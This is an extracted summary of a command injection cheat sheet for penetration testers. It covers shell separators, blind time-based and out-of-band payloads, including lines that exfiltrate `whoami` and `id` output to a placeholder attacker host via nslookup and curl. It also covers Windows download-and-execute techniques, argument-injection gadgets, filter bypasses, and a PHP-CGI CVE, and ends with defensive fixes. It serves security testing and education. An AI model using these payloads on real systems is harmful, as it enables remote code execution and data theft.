# Extracted: Vulnsy OS Command Injection Cheat Sheet
Source: 07-vulnsy-command-injection-cheatsheet.md | https://www.vulnsy.com/cheat-sheets/command-injection

- Vuln type / sub-variant: comprehensive - separators, blind (time/OOB DNS/HTTP), Windows specifics, argument injection gadget table, char-restricted bypasses, CVE-2024-4577, per-language defenses.
- Target type: any shell sink; argument-injection targets (curl/ssh/git/tar/find/wget/zip/mvn); PHP-CGI on Windows; network devices.
- Recon signal: output/error reflection, differential `&& true` vs `&& false ||`; a value starting with `-`/`--` accepted.
- Root cause: shell interpolation OR argv option parsing.
- Exploitation steps: separators/substitution; blind `; sleep 10` / `& ping -c 10` / Windows `&& ping -n 11` / `| timeout 10` / `; perl -e 'sleep 10'`; OOB `; nslookup $(whoami).c.attacker` / `| nslookup \`id|base64\`.c.attacker` / `; curl http://a/?d=$(id|base64 -w0)`; Windows certutil/curl download-exec, `%COMSPEC% /c`, `powershell -enc`, iex DownloadString; argv gadgets curl `--output`/`-K`, ssh `-oProxyCommand`, git `--upload-pack`, tar `--checkpoint-action=exec`, find `-exec`, wget `--use-askpass`, zip `-T -TT`, mvn `-Dexec.executable`.
- Bypasses: `${IFS}`/`${IFS}$9`, `{cat,/etc/passwd}`, `<`, `$'\x20'`, wildcards `/???/?s`, `w'h'o'am'i`, `bash<<<$(base64 -d<<<"aWQ=")`, `BASH_ENV=/dev/stdin bash <<<id`; CVE-2024-4577 PHP-CGI best-fit `%AD`->`-`.
- Impact: RCE; file exfil; privesc via GTFOBins/LOLBAS.
- Bounty: n/a (reference, 48 payloads + CVE table).
- Lesson: argument injection gadget table is the key artifact - even list-form execve is vulnerable to `-`-prefixed values; fix with `--` sentinel AND allowlist. Per-language safe form: Python subprocess list shell=False, Node execFile, Java ProcessBuilder, Go exec.Command, PHP proc_open array. 2024 CVE wave: network devices (Cisco/Fortinet/Ivanti/PAN), Jenkins, PHP-CGI.
